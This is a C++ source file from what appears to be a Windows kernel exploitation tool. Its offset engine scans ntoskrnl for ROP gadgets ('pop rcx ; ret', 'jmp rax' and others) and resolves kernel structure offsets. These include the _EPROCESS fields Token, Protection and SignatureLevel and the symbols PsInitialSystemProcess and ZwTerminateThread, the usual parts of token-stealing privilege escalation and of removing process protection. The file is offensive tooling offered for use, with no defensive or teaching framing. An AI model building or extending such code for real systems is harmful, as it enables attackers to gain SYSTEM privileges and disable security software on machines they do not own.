#include "offsets.h"
#include "global.h"
#include <stdio.h>
#include "NtoskrnlStructs.hpp"
#include "GadgetEngine.h"

bool initoffset(kerneloffsets & offsets, bool rop) {
    printf("[*] Initializing Dynamic Offset Engine...\n");

    ntstructs::NtoskrnlStructWalker w;
    w.Initialize();

    SymbolContext ctx{};
    InitializeSymbols(kDefaultNtosPath, GetSymbolPath(), ctx);
    ImageMapping img{};
    if (!MapImageFile(kDefaultNtosPath, img)) return false;

    if (rop) {
        auto GetGadget = [&](const std::string& query, ULONG64& target, bool needRet) {
            auto hits = FindGadgetByText(img, query, needRet);
            if (!hits.empty()) {
                target = hits[0]; // Grab the first valid hit
                printf("[+] Gadget ('%s') = 0x%llx\n", query.c_str(), target);
            }
            };

        GetGadget("pop rcx ; ret", offsets.GADGET_pop_rcx_ret, true);
        GetGadget("pop rdx ; ret", offsets.GADGET_pop_rdx_ret, true);
        GetGadget("pop rax ; ret", offsets.GADGET_pop_rax_ret, true);
        GetGadget("jmp rax", offsets.GADGET_jmp_rax, false);
        GetGadget("ret", offsets.GADGET_ret, false);
        return true;
    }

    auto ResolveField = [&](const char* structName, const char* fieldName, ULONG64& target) -> bool {
        auto field = w.GetField(structName, fieldName);
        if (field) { target = field->offset; return true; }
        return false;
        };

    if (!ResolveField("_EPROCESS", "ActiveProcessLinks", offsets.EP_ActiveProcessLinks)) return false;
    if (!ResolveField("_EPROCESS", "UniqueProcessId", offsets.EP_UniqueProcessId)) return false;
    if (!ResolveField("_EPROCESS", "ThreadListHead", offsets.EP_ThreadListHead)) return false;
    if (!ResolveField("_EPROCESS", "Token", offsets.EP_Token)) return false;
    if (!ResolveField("_ETHREAD", "ThreadListEntry", offsets.ET_ThreadListEntry)) return false;
    if (!ResolveField("_ETHREAD", "Cid", offsets.ET_Cid)) return false;
    if (!ResolveField("_KTHREAD", "StackBase", offsets.KT_StackBase)) return false;
    if (!ResolveField("_EPROCESS", "Protection", offsets.EP_PS_PROTECTION)) return false;
    if (!ResolveField("_EPROCESS", "SignatureLevel", offsets.EP_SignatureLevel)) return false;
    if (!ResolveField("_EPROCESS", "SectionSignatureLevel", offsets.EP_SectionSignatureLevel)) return false;




    // Resolve APIs
    auto kiApc = GetSymbolInfo(ctx, "KiApcInterrupt");
    if (kiApc) {
        offsets.KiApcInterruptBase = kiApc->rva;
        printf("[+] KiApcInterrupt Base: 0x%llx\n", kiApc->rva);
    }
    
    auto psinit = GetSymbolInfo(ctx, "PsInitialSystemProcess");
    if (psinit) {
        offsets.PsInitialSystemProcess = psinit->rva;
        printf("[+] PsInitialSystemProcess: 0x%llx\n", psinit->rva);
    }


    auto zwTerm = GetSymbolInfo(ctx, "ZwTerminateThread");
    if (zwTerm) {
        offsets.ZwTerminateThreadOffset = zwTerm->rva;
        printf("[+] ZwTerminateThread: 0x%llx\n", zwTerm->rva);
    }




    // Cleanup
    UnmapImageFile(img);
    SymCleanup(ctx.process);

    printf("\n[:0]= Everything dynamic and good !!! \n");
    return true;
}